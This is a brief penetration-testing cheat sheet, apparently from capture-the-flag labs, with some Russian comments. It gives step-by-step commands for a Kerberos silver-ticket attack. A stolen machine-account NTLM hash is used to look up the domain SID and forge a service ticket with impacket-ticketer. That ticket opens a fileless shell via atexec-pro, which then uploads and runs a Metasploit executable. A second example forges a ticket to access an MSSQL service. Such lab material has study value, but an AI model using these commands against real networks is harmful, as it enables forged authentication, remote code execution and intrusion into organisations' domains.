TOOLS:https://github.com/Ridter/atexec-pro.git

Steps:
1. get domain SID using lookupsid
2. prepare siverticket with ticketer
3. run atexec-pro for filesless access (wo port 445) and get shell

Setup:
* we have hash of the domain - PC-FILESRV01$:1120:aad3b435b51404eeaad3b435b51404ee:e66f5cf1a026516d1d2220130d8d13c4

```bash
proxychains impacket-lookupsid HOLO.LIVE/'PC-FILESRV01$'@10.201.126.30 -hashes :e66f5cf1a026516d1d2220130d8d13c4
#Получаем SID домена: S-1-5-21-471847105-3603022926-1728018720

#prepare silver ticket
proxychains impacket-ticketer -nthash e66f5cf1a026516d1d2220130d8d13c4 -domain-sid S-1-5-21-471847105-3603022926-1728018720 -dc-ip 10.201.126.30 -domain holo.live -spn HOST/PC-FILESRV01.holo.live 'watamet'
export KRB5CCNAME=watamet.ccache

#use atexec-pro
proxychains python3 atexec-pro.py PC-FILESRV01.holo.live -k -no-pass -dc-ip 10.201.126.30

#Внутри шелла:
#ATShell (@PC-FILESRV01.holo.live)> upload /root/THM/Holo/binaries/msf_win_x64.exe C:\Windows\Tasks\msf.exe
#ATShell (@PC-FILESRV01.holo.live)> C:\Windows\Tasks\msf.exe

```

another example for MSSQL
```bash
# Domain SID + Service hash > get ticket for MSSQL
impacket-ticketer -nthash 69596c7aa1e8daee17f8e78870e25a5c -domain-sid S-1-5-21-2330692793-3312915120-706255856 -domain breach.vl -spn MSSQLSvc/breachdc.breach.vl:1433 Christine.Bruce

export KRB5CCNAME=Christine.Bruce.ccache 

# get access to MSSQL using ticket
impacket-mssqlclient Christine.Bruce@BREACHDC.BREACH.VL -k -no-pass
```